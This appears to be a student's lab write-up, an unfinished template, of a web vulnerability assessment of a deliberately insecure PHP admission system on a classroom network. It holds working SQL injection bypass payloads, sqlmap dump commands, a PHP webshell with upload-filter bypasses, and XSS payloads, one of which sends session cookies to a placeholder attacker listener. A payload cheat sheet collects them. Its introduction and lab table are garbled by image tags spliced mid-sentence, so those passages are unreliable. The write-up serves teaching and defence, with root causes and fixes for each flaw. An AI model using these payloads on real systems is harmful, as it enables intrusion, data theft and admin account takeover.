<!--
  FILL-IN CHECKLIST (HTML comments don't render on the GitHub wiki)
  1. Every ![image](PASTE-SCREENSHOT-*.png) line -> delete it and drag your real screenshot into the editor in its place (keep the bold label above it).
  2. Every <PASTE ...> block -> replace with the real request / response text copied from Burp (right-click -> Copy, or select the raw pane).
  3. Every *(confirm ...)* note -> check it against what YOU saw on 192.168.77.90, fix the text if it differs, then delete the note.
  4. If a primary finding doesn't work on the box, promote Finding 5 (backup) and renumber. Only the best four are scored.
-->

# Online Admission System - Web Application Vulnerability Assessment

Black-box assessment of the SEC-335 Online Admission System at `http://192.168.77.90/`. Four distinct vulnerability classes were found and exploited end to end: **SQL injection**, **unrestricted file upload leading to remote code execution**, **cross-site scripting**, and **broken access control (IDOR)**. A fifth finding (**information disclosure**) is included as a backup. Each finding is documented from an attacker's perspective. It covers how the flaw was discovered, th
<img width="715" height="453" alt="Screenshot 2026-11-17 082608" src="https://github.com/user-attachments/assets/b843cc87-f7f2-4328-ab4c-a91ebd73c568" />
<img width="728" height="419" alt="Screenshot 2026-11-17 082750" src="https://github.com/user-attachments/assets/b4770ac4-748a-4f30-8bce-f1569b49e4f5" />
<img width="633" height="218" alt="Screenshot 2026-11-17 084400" src="https://github.com/user-attachments/assets/141bf5bf-a9c4-4aba-962e-10836fd0ee21" />
<img width="716" height="489" alt="Screenshot 2026-11-17 084454" src="https://github.com/user-attachments/assets/569d91b8-bb7a-4699-b4f4-b96d250b1372" />
<img width="787" height="260" alt="Screenshot 2026-11-17 104740" src="https://github.com/user-attachments/assets/948121f5-f044-4a0d-8f2d-6667f1d61963" />
<img width="783" height="422" alt="Screenshot 2026-11-17 115345" src="https://github.com/user-attachments/assets/8adea4be-13d0-4485-b857-14df90edb6c3" />
<img width="1040" height="492" alt="Screenshot 2026-11-17 193427" src="https://github.com/user-attachments/assets/e8977685-75fb-4e6f-8d3a-414278ddce04" />
<img width="1048" height="524" alt="Screenshot 2026-11-17 193617" src="https://github.com/user-attachments/assets/7f5de1cd-4316-481a-8fb4-abf5e65551f8" />
<img width="1070" height="374" alt="Screenshot 2026-11-17 193630" src="https://github.com/user-attachments/assets/cb276729-e65c-46d8-a334-2995d5125cc0" />
<img width="275" height="182" alt="Screenshot 2026-11-30 145215" src="https://github.com/user-attachments/assets/79542a59-61c0-4815-b766-bc267f501f1f" />
<img width="698" height="449" alt="Screenshot 2026-11-30 145416" src="https://github.com/user-attachments/assets/6bce933a-6725-4d68-8fe9-b83db5534643" />
<img width="472" height="227" alt="Screenshot 2026-11-30 151914" src="https://github.com/user-attachments/assets/43df70d7-1b01-4c08-b110-647636d022b2" />
<img width="623" height="199" alt="Screenshot 2026-11-30 152012" src="https://github.com/user-attachments/assets/79309282-d6bf-40ec-9bd6-d861dd377851" />
<img width="694" height="384" alt="Screenshot 2026-11-30 152108" src="https://github.com/user-attachments/assets/7cf74762-7a5c-41ae-af1a-28f07e1c5b10" />
<img width="809" height="405" alt="Screenshot 2026-11-17 081144" src="https://github.com/user-attachments/assets/97ac09ac-22b9-4b9b-b928-785ae45dfe80" />
e exact request sent, the server's response, the resulting effect, the root cause, and the security impact. Each one 
<img width="275" height="182" alt="Screenshot 2026-11-30 145215" src="https://github.com/user-attachments/assets/2e3b01f4-630b-4e3d-8c5d-9cbdbabf5d3e" />
is mapped to OWASP/CWE/MITRE ATT&CK and paired with a fix.

> **Attribution:** The target is based on the free *Online Admission System* PHP project from [projectworlds](https://projectworlds.com/free-projects/php-projects/), modified by the instructor to be insecure for this lab.

## Lab Environment

| Item                          | Value                                                                        |
|-------------------------------|------------------------------------------------------------------------------|
| Target                        | Online Admission System `http://192.168.77.90/` (isolated classroom LAN)     |
| Scope                         | **`192.1
<img width="698" height="449" alt="Screenshot 2026
<img width="694" height="384" alt="Screenshot 2026-11-30 152108" src="https://github.com/user-attachments/assets/0f2a11d0-b94c-4361-bf2e-974b29dcad61" />

<img width="623" height="199" alt="Screenshot 2026-11-30 152012" src="https://github.com/user-attachments/assets/59dc689d-db2d-46c1-b5a9-b1d531fc0f19" />
-11-30 145416" src="https://github.com/user-attachments/assets/ec64e569-673f-4ca8-ab33-b7c2b78b9728
<img width="472" height="227" alt="Screenshot 2026-11-30 151914" src="https://github.com/user-attachments/assets/f8f80b03-e078-4f2a-a3a2-b41ec6fe72c2" />
" />
68.77.90` ONLY** - no scanning or attacking anything else            |
| Stack fingerprint             | Plain PHP (no framework) + MySQL + Apache *(confirm from `Server` / `X-Powered-By` headers, `PHPSESSID` cookie, raw MySQL error text)* |
| Applicant account             | `<student-id>` / `<password>` *(confirm: issued when you register through the admission form)* |
| Second applicant (victim)     | `<student-id-2>` / `<password-2>` - registered by me so IDOR testing only touches my own data |
| Admin access                  | obtained through Finding 1 - no password used                                |
| Attacker box                  | Kali (`bthomas`) - Firefox, Burp Suite Community, sqlmap, gobuster, `nc`     |
| Web-server user (post-RCE)    | `www-data` *(confirm against your own `id` output)*                          |

### Setup

Same Burp workflow as week 11. Firefox proxies every request through Burp (`127.0.0.1:8080`), so each request can be inspected, tampered with, and replayed before it reaches the server. Burp's Proxy history doubles as the evidence log for this assessment.

```
# Firefox → Settings → Network → Manual proxy: HTTP Proxy 127.0.0.1 : 8080 (also use for HTTPS)
# Burp → Temporary project → Use Burp defaults
# Proxy → Intercept: load http://192.168.77.90/ to confirm the request appears in Burp
```

**Screenshot 0 - Burp intercepting the lab URL:**
![image](PASTE-SCREENSHOT-0-burp-intercept-lab-url.png)

**Method used for every finding**

1. **Map** - click through every page as anonymous, applicant, and admin; read Burp history for every form, parameter, and cookie.
2. **Probe** - send a harmless canary or a single `'` and compare the **raw response** (Burp / `Ctrl+U`), not the rendered page.
3. **Exploit** - build the payload, send it through Burp, and capture request + response + effect.
4. **Document** - root cause, impact, fix, and mappings.

> **Distinctness rule (from the rubric):** a duplicate root cause scores 0. SQL injection in `adminlogin.php`, `viewform.php`, and `admin.php` is **one** finding (one root cause: string-concatenated SQL), so it is written up once, with the extra injectable parameters listed as additional instances.

* * *

## Application Map

Built from Burp Proxy history while clicking through every role. *(Confirm every row against your own history and add anything the instructor added.)*

| Endpoint                   | Method   | Who        | What it does                     | Interesting input                                  |
|----------------------------|----------|------------|----------------------------------|----------------------------------------------------|
| `/index.php`               | GET/POST | anyone     | Home page + applicant login      | `u_id`, `u_ps`                                     |
| `<registration page>`      | POST     | anyone     | New applicant registration       | name / contact fields *(confirm page name)*        |
| `/adminlogin.php`          | POST     | anyone     | Admin login                      | `a_id`, `a_ps` *(confirm in view-source)*          |
| `/documents.php`           | POST     | applicant  | Upload admission documents       | file fields `fpic`, `ftndoc`, `ftcdoc`, `fdmdoc`, `fdcdoc`, `fide`, `fsig` |
| `/viewform.php`            | GET      | applicant/admin | View a submitted application | `id`                                               |
| `/viewdoc.php`             | GET      | applicant/admin | View uploaded documents      | `id`                                               |
| `/admin.php`               | GET/POST | admin      | Admin dashboard / applicant list | `markof`                                           |
| `/adminac.php`             | GET      | admin      | Admin accept / decision action   | `id`                                               |
| `/studentproof/`           | GET      | anyone     | Upload storage directory         | uploaded files land here                           |

**Screenshot 0b - Burp site map / proxy history showing the endpoints above:**
![image](PASTE-SCREENSHOT-0b-burp-site-map.png)

* * *

## Findings Summary

| #  | Finding                                   | Vulnerability class          | Vulnerable input                    | Key payload / action                          | Effect demonstrated                         | Tools          | OWASP (2021) | CWE      |
|----|-------------------------------------------|------------------------------|-------------------------------------|-----------------------------------------------|---------------------------------------------|----------------|--------------|----------|
| 1  | SQLi: Admin Auth Bypass + DB Dump         | SQL injection                | `adminlogin.php` → `a_id`; `viewform.php` → `id` | `' OR '1'='1'#`; `sqlmap --dump`  | admin access with no password; full DB dump | Burp, sqlmap   | A03          | CWE-89   |
| 2  | Unrestricted File Upload → RCE            | Unrestricted upload / RCE    | `documents.php` → `fpic` (file)     | upload `shell.php`, request `?cmd=id`         | OS command execution as `www-data`          | Burp, browser  | A04 / A03    | CWE-434  |
| 3  | Stored Cross-Site Scripting               | Stored XSS                   | applicant form field *(confirm which)* → rendered in admin view | `<img src=x onerror=alert(document.domain)>` | attacker JavaScript runs in the admin's browser | Burp, browser | A03 | CWE-79 |
| 4  | IDOR: Viewing Other Applicants' Records   | Broken object-level authz    | `viewform.php` / `viewdoc.php` → `id` | change `id` to another applicant's         | read another applicant's PII and documents  | Burp Repeater  | A01          | CWE-639  |
| 5  | *(backup)* Information Disclosure         | Directory listing / leftover files | `/studentproof/`, verbose errors | browse the upload dir unauthenticated         | every applicant's uploaded ID documents exposed | browser, gobuster | A05      | CWE-548 / CWE-209 |

> ATT&CK: all findings start at **T1190 (Exploit Public-Facing Application)**. Per-finding sub-techniques are noted in each entry.

* * *

## Finding 1 - SQL Injection: Admin Authentication Bypass + Database Dump

**Where:** `/adminlogin.php` (POST, `a_id`), also `/viewform.php?id=` | **Tools:** Burp Suite, sqlmap | **OWASP:** A03 Injection | **CWE:** CWE-89 (SQL Injection) | **ATT&CK:** T1190, T1078 (Valid Accounts)

**Vulnerable input:** the **Admin ID** field (`a_id`) on the admin login form, plus the `id` parameter on `viewform.php`. Both are concatenated directly into a SQL query.

### How it was discovered

1. The application map showed two login forms (applicant `index.php` and admin `adminlogin.php`). Login forms always query a database, which makes them the first injection candidate.
2. Sent a normal failed login (`a_id=test`) and then a single quote (`a_id=test'`) and compared the two raw responses in Burp. The quote produced a **MySQL error** *(confirm: or a blank page / different response length)* instead of the normal "invalid login" message. That proves the input is being placed inside a SQL string.
3. Confirmed with a boolean pair: `' OR '1'='1'#` (always true) behaves differently from `' OR '1'='2'#` (always false).

**Screenshot 1a - Entry point: admin login form (view-source showing the `a_id` field name):**
![image](PASTE-SCREENSHOT-1a-admin-login-form.png)

**Screenshot 1b - Probe: single quote produces a SQL error:**
![image](PASTE-SCREENSHOT-1b-quote-sql-error.png)

### Payload / request

Typed into the login form (Burp Intercept on):

```
Admin ID: ' OR '1'='1'#
Password: anything
```

Captured request in Burp:

```
POST /adminlogin.php HTTP/1.1
Host: 192.168.77.90
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<session>

<PASTE the exact body from Burp - should look like: a_id=%27+OR+%271%27%3D%271%27%23&a_ps=anything&...>
```

**Screenshot 1c - Crafted request: Burp Intercept/Repeater showing the injected `a_id`:**
![image](PASTE-SCREENSHOT-1c-burp-injected-login.png)

### Server response

```
<PASTE the response status line + key headers from Burp - e.g. the 302 redirect / Location header / Set-Cookie that logs you in>
```

### Result

Logged into the **admin dashboard** without knowing any admin password *(confirm: note which admin account name is shown)*.

**Screenshot 1d - Result: admin dashboard after the bypass (no password used):**
![image](PASTE-SCREENSHOT-1d-admin-dashboard-bypass.png)

### Data extraction (same root cause, second effect)

The same concatenated-SQL flaw exists in `viewform.php?id=`. sqlmap automates it into a full database dump. For the POST login form, save the request from Burp (right-click → *Copy to file* → `login.req`) so sqlmap sends the exact body, including the submit-button field.

```bash
# GET parameter (authenticated page - pass your session cookie)
sqlmap -u "http://192.168.77.90/viewform.php?id=1" --cookie="PHPSESSID=<session>" --batch --dbms=mysql
sqlmap -u "http://192.168.77.90/viewform.php?id=1" --cookie="PHPSESSID=<session>" --batch --dbs
sqlmap -u "http://192.168.77.90/viewform.php?id=1" --cookie="PHPSESSID=<session>" --batch -D <db> --tables
sqlmap -u "http://192.168.77.90/viewform.php?id=1" --cookie="PHPSESSID=<session>" --batch -D <db> -T <admin-table> --dump

# POST login form from the saved Burp request
sqlmap -r login.req -p a_id --batch --dbms=mysql --current-db
```

*(confirm: the exact parameter name - `id` vs `ID` vs `eid` - from your own Burp history; add `--flush-session` if results look cached.)*

**Screenshot 1e - sqlmap injection-point block (parameter, type, title):**
![image](PASTE-SCREENSHOT-1e-sqlmap-injection-point.png)

**Screenshot 1f - sqlmap `--dump` of the admin / applicant table:**
![image](PASTE-SCREENSHOT-1f-sqlmap-dump.png)

**Additional instances of the same flaw** *(list any you confirmed - they strengthen the finding but are NOT separate findings)*: `admin.php` → `markof`, `adminac.php` → `id`, `viewdoc.php` → `id`, `index.php` → `u_id`.

### Why it works (root cause)

The login handler builds its query by pasting the form input straight into the SQL string, along the lines of:

```sql
SELECT * FROM <admin_table> WHERE <id_col> = '' OR '1'='1'#' AND <pw_col> = 'anything'
```

*(confirm: replace with the real query if the error message printed it.)* The `'` closes the ID string early, `OR '1'='1'` makes the `WHERE` clause true for every row, and `#` comments out the password check. MySQL returns the first admin row and the application treats that as a successful login.

### Security impact

- **Complete authentication bypass** for the most privileged role. Anyone on the network can become admin and view, accept, or reject every application.
- **Full database read.** sqlmap dumped every applicant's personal data and the admin credentials *(confirm: note whether passwords are stored in plaintext - if so, that is an additional A02 / CWE-256 weakness)*.
- The flaw is **systemic**: the same pattern appears in several files, so patching one page does not fix it.

### Fix

Use prepared statements with bound parameters everywhere input reaches SQL, and verify passwords with `password_hash()` / `password_verify()` instead of comparing them in the query:

```php
$stmt = $conn->prepare("SELECT * FROM admin WHERE a_id = ?");
$stmt->bind_param("s", $a_id);
$stmt->execute();
$row = $stmt->get_result()->fetch_assoc();
if ($row && password_verify($a_ps, $row['a_ps'])) { /* login */ }
```

Also: show a generic login-failure message (never raw MySQL errors), and use a least-privilege DB account.

* * *

## Finding 2 - Unrestricted File Upload → Remote Code Execution

**Where:** `/documents.php` (POST multipart, file field `fpic`) → `/studentproof/` | **Tools:** Burp Suite, browser | **OWASP:** A04 Insecure Design / A03 | **CWE:** CWE-434 (Unrestricted Upload of File with Dangerous Type) | **ATT&CK:** T1190, T1505.003 (Web Shell)

**Vulnerable input:** the **photo upload** field (`fpic`) on the applicant's document-upload page. The other document fields (`ftndoc`, `fide`, `fsig`, ...) are handled the same way *(confirm)*.

### How it was discovered

1. Logged in as my applicant account and opened the **Upload Documents** page. Burp shows it posts `multipart/form-data` to `documents.php`.
2. Uploaded a normal `.jpg` to learn where files are stored. The file appeared at `/studentproof/<filename>` *(confirm: from the success message, the view-documents page, or the directory listing in Finding 5)*. That told me the original filename/extension is kept and the file is served from inside the web root.
3. Uploaded a harmless PHP test file to see whether `.php` is accepted and executed. *(confirm what happened: accepted as-is / rejected on extension / rejected on Content-Type.)*

**Screenshot 2a - Entry point: Upload Documents form (`documents.php`, `fpic` field):**
![image](PASTE-SCREENSHOT-2a-upload-form.png)

### Payload / request

One-line webshell (`nano shell.php`):

```php
<?php echo shell_exec($_GET["cmd"]); ?>
```

Uploaded through the photo field with Burp Intercept on:

```
POST /documents.php HTTP/1.1
Host: 192.168.77.90
Cookie: PHPSESSID=<applicant-session>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary<...>

------WebKitFormBoundary<...>
Content-Disposition: form-data; name="fpic"; filename="shell.php"
Content-Type: image/jpeg

<?php echo shell_exec($_GET["cmd"]); ?>
------WebKitFormBoundary<...>
<PASTE the remaining parts of the real request - other file fields / submit button>
```

*(confirm: was it accepted unchanged, or did you have to bypass a filter? Keep the row you used and delete the rest.)*

| Filter behaviour observed                | Bypass used                                                  |
|------------------------------------------|--------------------------------------------------------------|
| No filtering                             | upload `shell.php` as-is                                     |
| Checks the declared `Content-Type`       | in Burp, change the file part's `Content-Type` to `image/jpeg` |
| Blacklists `.php` by extension           | rename to `shell.phtml` / `shell.php5` / `shell.pht` / `shell.PhP` |
| Checks the file's magic bytes            | prepend `GIF89a;` to the shell body                          |

**Screenshot 2b - Crafted request: Burp showing `filename="shell.php"` (and any header you tampered with):**
![image](PASTE-SCREENSHOT-2b-burp-upload-request.png)

### Server response

```
<PASTE the response status + the success message / page text confirming the upload>
```

**Screenshot 2c - Server response: upload accepted:**
![image](PASTE-SCREENSHOT-2c-upload-success.png)

### Result

Requested the uploaded file and passed a command:

```
http://192.168.77.90/studentproof/shell.php?cmd=id
http://192.168.77.90/studentproof/shell.php?cmd=ls%20-la
http://192.168.77.90/studentproof/shell.php?cmd=cat%20../<db-config-file>.php
```

`id` returned `uid=33(www-data) gid=33(www-data) groups=33(www-data)` *(confirm against your output)*. The server executed my PHP. Listing the web root showed the database connection file, and reading it revealed the MySQL credentials *(confirm the filename and what it contained)*.

**Screenshot 2d - Result: webshell `id` output:**
![image](PASTE-SCREENSHOT-2d-webshell-id.png)

**Screenshot 2e - Result: reading the DB config file through the webshell:**
![image](PASTE-SCREENSHOT-2e-webshell-db-config.png)

### Why it works (root cause)

`documents.php` moves the uploaded file into `/studentproof/` without checking that it is really an image. It **keeps the attacker's filename and `.php` extension**, and the directory sits **inside the web root**, where Apache hands `.php` files to the PHP interpreter. Requesting the file therefore runs it, and `shell_exec($_GET["cmd"])` runs whatever command is in the URL.

### Security impact

- **Remote code execution** as `www-data`, the highest-impact web finding there is. The attacker can read, modify, or delete application files, read the DB credentials and connect to the database directly, and plant persistence.
- Only a free applicant account is needed (anyone can register), so this is effectively **unauthenticated RCE**.
- The server becomes a foothold for pivoting further into the network.

### Fix

- **Allow-list** extensions (`.jpg`, `.png`, `.pdf`) and verify real content server-side (`finfo_file()`, `getimagesize()`, re-encode images).
- Generate a **random server-side filename**; never keep the user's extension.
- Store uploads **outside the web root** (or disable script execution in the upload directory: `php_admin_flag engine off` / remove the PHP handler), and serve files through a download script that checks ownership.

* * *

## Finding 3 - Stored Cross-Site Scripting

**Where:** applicant form field `<field-name>` on `<form-page>.php` → rendered unescaped on `<admin-or-view-page>.php` *(confirm all three)* | **Tools:** Burp Suite, browser | **OWASP:** A03 Injection | **CWE:** CWE-79 (Cross-site Scripting) | **ATT&CK:** T1190, T1059.007 (JavaScript), T1539 (Steal Web Session Cookie)

**Vulnerable input:** the `<field-name>` text field *(confirm: e.g. name / address / other free-text field)* on the admission form. It is stored in the database and printed back into the page with no HTML escaping.

### How it was discovered

1. Filled every free-text field on the admission form with a unique canary (`xssTEST1`, `xssTEST2`, ...) plus an HTML tag (`<b>canary</b>`).
2. Opened every page that displays the application (applicant view **and** the admin view, using the admin session from Finding 1) and searched the **raw response** (`Ctrl+U` / Burp) for each canary.
3. In `<field-name>` the `<b>` tag came back **unencoded** (`<b>canary</b>` rather than `&lt;b&gt;canary&lt;/b&gt;`) and rendered bold. The field is an HTML injection sink.

**Screenshot 3a - Entry point: the form field holding the canary:**
![image](PASTE-SCREENSHOT-3a-form-field-canary.png)

**Screenshot 3b - Probe: view-source showing the canary tag unescaped:**
![image](PASTE-SCREENSHOT-3b-viewsource-unescaped.png)

### Payload / request

A quote-free payload, so it can't break the SQL `INSERT` on its way into the database (lesson from week 11):

```html
<img src=x onerror=alert(document.domain)>
```

Proof that the session cookie is readable by script (no `HttpOnly` flag):

```html
<script>alert(document.cookie)</script>
```

Captured request:

```
POST /<form-page>.php HTTP/1.1
Host: 192.168.77.90
Cookie: PHPSESSID=<applicant-session>
Content-Type: application/x-www-form-urlencoded

<PASTE the body from Burp - the <field-name> parameter should contain the URL-encoded payload>
```

**Screenshot 3c - Crafted request: Burp showing the payload in the field:**
![image](PASTE-SCREENSHOT-3c-burp-xss-request.png)

### Server response

```
<PASTE the response from the page that renders the record - search it for the payload and show it unescaped>
```

### Result

When the page that displays my application loads (including in the **admin's** session), the browser runs my JavaScript. The alert box fires, and `document.cookie` shows the `PHPSESSID` value.

**Screenshot 3d - Result: alert firing in the admin view:**
![image](PASTE-SCREENSHOT-3d-xss-alert-admin-view.png)

**Screenshot 3e - Result: `document.cookie` alert showing the session ID (cookie is not HttpOnly):**
![image](PASTE-SCREENSHOT-3e-xss-cookie-alert.png)

*(Optional, stronger impact: catch the admin's cookie on Kali with `python3 -m http.server 8888` and the payload `<script>new Image().src="http://<KALI-IP>:8888/c="+document.cookie</script>`, then replay it in your browser to become admin. Screenshot the listener log and the admin page after the replay.)*

> If the stored path turns out to be escaped on your box, run the same canary test against every **reflected** parameter (search boxes, error messages, `?id=`). A reflected XSS is still the same vulnerability class and still counts as this finding.

### Why it works (root cause)

The application saves the field as-is and later `echo`es it straight into the HTML (`echo $row['<field>'];`) without `htmlspecialchars()`. The browser can't tell the attacker's markup from the page's own markup, so injected tags and event handlers execute.

### Security impact

- The payload is **stored** and fires for **everyone who views the record**, including administrators reviewing applications. No link needs to be clicked.
- Because `PHPSESSID` lacks `HttpOnly`, the script can read the admin's session and send it to the attacker, which leads to **admin account takeover**. Script running as the admin can also accept or reject applications on the admin's behalf.

### Fix

- Encode on output everywhere: `htmlspecialchars($value, ENT_QUOTES, 'UTF-8')`.
- Set session cookies `HttpOnly`, `Secure`, and `SameSite=Lax/Strict`.
- Add a `Content-Security-Policy` header that blocks inline scripts.
- Validate input to the expected format (names don't need `<` or `>`).

* * *

## Finding 4 - IDOR: Viewing Other Applicants' Records

**Where:** `/viewform.php?id=` and `/viewdoc.php?id=` | **Tools:** Burp Repeater | **OWASP:** A01 Broken Access Control | **CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key) | **ATT&CK:** T1190

**Vulnerable input:** the `id` parameter that selects which application / document set to display.

### How it was discovered

1. Logged in as **applicant A** and opened *View Form*. Burp shows the page is loaded with `GET /viewform.php?id=<A's id>`. The record is chosen by a number in the URL.
2. Registered a second applicant, **applicant B**, so I had a victim record I own and no other student's data was touched.
3. While still logged in as A, sent the request to Repeater and changed `id` to B's value. *(confirm: IDs are sequential / predictable - note the pattern.)*

**Screenshot 4a - Entry point: applicant A's own form with `id` visible in the URL / Burp:**
![image](PASTE-SCREENSHOT-4a-own-form-id.png)

### Payload / request

```
GET /viewform.php?id=<applicant-B-id> HTTP/1.1
Host: 192.168.77.90
Cookie: PHPSESSID=<applicant-A-session>
```

Same test against documents:

```
GET /viewdoc.php?id=<applicant-B-id> HTTP/1.1
Host: 192.168.77.90
Cookie: PHPSESSID=<applicant-A-session>
```

**Screenshot 4b - Crafted request: Burp Repeater with `id` changed to applicant B (A's cookie):**
![image](PASTE-SCREENSHOT-4b-repeater-id-changed.png)

### Server response

```
<PASTE the HTTP 200 response - highlight applicant B's name / details in the body>
```

### Result

The server returned **applicant B's full application** *(confirm what fields were exposed: name, DOB, address, phone, marks, uploaded ID documents, etc.)* to applicant A's session.

**Screenshot 4c - Result: applicant B's record displayed in applicant A's session:**
![image](PASTE-SCREENSHOT-4c-victim-record-exposed.png)

*(Also test: open the same URL in a private window with **no** cookie. If it still renders, the page doesn't check authentication at all - note that here (CWE-862 Missing Authorization) as part of this finding.)*

### Why it works (root cause)

`viewform.php` loads whatever record the `id` parameter names (`SELECT ... WHERE id = $_GET['id']`). It **never checks that the record belongs to the logged-in applicant**. The session proves *who* you are, but the page never asks whether you're *allowed to see this record*.

> **Why this is distinct from Finding 1:** it uses the same parameter as the SQL injection, but it's a different flaw. Switching to prepared statements fixes Finding 1 and leaves this IDOR fully exploitable with a plain, valid number.

### Security impact

- Any registered applicant can enumerate **every other applicant's personal data and identity documents** by counting through IDs. That is a mass PII breach with no special tools needed.
- Exposed documents (ID proofs, certificates, signatures) enable identity theft and fraud against the applicants.

### Fix

Authorize every object access on the server. Take the owner from the session, not from the URL:

```php
$stmt = $conn->prepare("SELECT * FROM applications WHERE id = ? AND student_id = ?");
$stmt->bind_param("is", $_GET['id'], $_SESSION['student_id']);
```

Admins get a separate, role-checked code path. Using non-guessable identifiers (UUIDs) slows enumeration but is not a fix on its own.

* * *

## Finding 5 *(Backup)* - Information Disclosure: Upload Directory Listing & Leftover Files

**Where:** `/studentproof/`, verbose MySQL errors, leftover project files | **Tools:** browser, gobuster | **OWASP:** A05 Security Misconfiguration | **CWE:** CWE-548 (Directory Listing), CWE-209 (Error Message Containing Sensitive Information), CWE-538 (Files Accessible to External Parties) | **ATT&CK:** T1190, T1083 (File and Directory Discovery)

**Vulnerable input / entry point:** direct URL requests to the upload directory and other paths that should not be public.

### How it was discovered

```
http://192.168.77.90/robots.txt
http://192.168.77.90/studentproof/
http://192.168.77.90/<nonexistent-page>.php
```

```bash
gobuster dir -u http://192.168.77.90/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,sql,bak,zip
```

*(confirm what you found. Projectworlds downloads usually ship a `.sql` database dump and a DB connection file. Note any that are reachable from the web.)*

**Screenshot 5a - Entry point / request: browsing `/studentproof/` with no session (private window):**
![image](PASTE-SCREENSHOT-5a-studentproof-request.png)

**Screenshot 5b - gobuster output showing exposed paths:**
![image](PASTE-SCREENSHOT-5b-gobuster-results.png)

### Server response / result

```
<PASTE the response - e.g. "Index of /studentproof" with the file list, or the leaked file contents>
```

Apache returned an **"Index of /studentproof"** page listing every applicant's uploaded document, readable with no login *(confirm)*.

**Screenshot 5c - Result: directory listing exposing applicants' uploaded documents:**
![image](PASTE-SCREENSHOT-5c-directory-listing.png)

### Why it works (root cause)

Apache `Options Indexes` is enabled on the upload directory. Uploads are stored in the public web root with no access control. Development leftovers and raw database errors are left enabled in production.

### Security impact

Unauthenticated bulk download of every applicant's identity documents. It also hands the attacker a map: the listing reveals exactly where an uploaded webshell lands (Finding 2), and verbose SQL errors reveal the query structure used in Finding 1.

### Fix

Disable directory indexing (`Options -Indexes`), move uploads outside the web root behind an ownership check, delete leftover files (`.sql`, backups, notes) from the server, and show generic error pages (`display_errors = Off`).

* * *

## Other Candidates Checked

| Candidate                               | How to test                                                             | Result *(fill in)*  |
|-----------------------------------------|-------------------------------------------------------------------------|---------------------|
| Plaintext / weak password storage       | look at the password column in the Finding 1 dump                       |                     |
| CSRF on state-changing actions          | check admin accept/reject and form submits for anti-CSRF tokens         |                     |
| No login lockout / rate limiting        | send 20 wrong passwords with Burp Intruder, watch for lockout           |                     |
| Missing auth on admin pages             | request `admin.php` / `adminac.php` in a private window with no cookie  |                     |

* * *

## Payload Cheat Sheet

Keep single quotes **out** of anything that has to survive a SQL string on its way to an HTML sink.

| Goal              | Payload                                                     | Notes                                |
|-------------------|-------------------------------------------------------------|--------------------------------------|
| SQLi probe        | `'`                                                         | compare raw response vs normal       |
| Always-true login | `' OR '1'='1'#`                                             | `#` comments out the password check  |
| Comment styles    | `#` , `-- -` , `--%20`                                      | `--` needs a trailing space          |
| Column count      | `1' ORDER BY n-- -`                                         | raise `n` until it errors            |
| UNION probe       | `-1' UNION SELECT 1,2,3-- -`                                | match the column count               |
| XSS (quote-free)  | `<img src=x onerror=alert(document.domain)>`                | survives the SQL string              |
| Cookie read       | `<script>alert(document.cookie)</script>`                   | works only if not HttpOnly           |
| Webshell          | `<?php echo shell_exec($_GET["cmd"]); ?>`                  | then `?cmd=id`                       |
| Upload bypasses   | `.phtml` `.php5` `.pht` `.PhP` / `Content-Type: image/jpeg` / `GIF89a;` | match the filter you saw |

```bash
sqlmap -u "http://192.168.77.90/viewform.php?id=1" --cookie="PHPSESSID=..." --batch --dbms=mysql   # detect
sqlmap -u "..." --cookie="..." --batch --dbs                                                       # enumerate
sqlmap -u "..." --cookie="..." --batch -D <db> -T <table> --dump                                   # dump
sqlmap -r login.req -p a_id --batch --dbms=mysql                                                   # POST form from Burp
```

* * *

## Rubric Submission Checklist

- [ ] **Findings 1-4** (15 pts each): each one has the exact request/payload, the server response, the demonstrated effect, and the vulnerable input named, and each is a **different root cause**
- [ ] **Screenshots** (20 pts): every attack step has a labeled screenshot (entry point → crafted request → result); Burp tampered requests visible for Findings 1, 2, 3, 4
- [ ] **Explanations** (20 pts): every finding has discovery steps, payload + why it works (root cause), and security impact
- [ ] Backup Finding 5 included (best four are scored)
- [ ] All `*(confirm)*` notes resolved and all `<PASTE ...>` blocks replaced
- [ ] Scope respected: only `192.168.77.90` touched; IDOR tested against my own second account

* * *

## Sources

- **Base application:** projectworlds *Online Admission System* (PHP/MySQL) - https://projectworlds.com/free-projects/php-projects/ (modified by the instructor for this lab)
- **Public advisories for the unmodified base app** (background only; findings above were confirmed on the lab box):
  - [CVE-2025-8471](https://nvd.nist.gov/vuln/detail/CVE-2025-8471) - SQLi in `adminlogin.php` (`a_id`)
  - [CVE-2025-8496](https://nvd.nist.gov/vuln/detail/CVE-2025-8496) - SQLi in `viewform.php` (`id`)
  - [CVE-2025-8436](https://nvd.nist.gov/vuln/detail/CVE-2025-8436) - SQLi in `viewdoc.php`
  - [CVE-2025-8338](https://nvd.nist.gov/vuln/detail/CVE-2025-8338) - SQLi in `adminac.php` (`id`)
  - [CVE-2025-8247](https://nvd.nist.gov/vuln/detail/CVE-2025-8247) - SQLi in `admin.php` (`markof`)
  - [CVE-2024-0783](https://nvd.nist.gov/vuln/detail/CVE-2024-0783) - unrestricted upload in `documents.php`
- **OWASP Top 10 (2021)** - A01 Broken Access Control, A03 Injection, A04 Insecure Design, A05 Security Misconfiguration
- **CWE** - CWE-79, CWE-89, CWE-209, CWE-434, CWE-538, CWE-548, CWE-639, CWE-862
- **MITRE ATT&CK** - T1190 (Exploit Public-Facing Application), T1078 (Valid Accounts), T1505.003 (Web Shell), T1059.007 (JavaScript), T1539 (Steal Web Session Cookie), T1083 (File and Directory Discovery)
- **Tools** - Burp Suite Community, sqlmap, gobuster, Firefox dev tools
- **Methodology reference** - [week 11 lab](https://github.com/RGBeann/sec-335/wiki/week-11-lab) (eLECTRA guided exploitation)
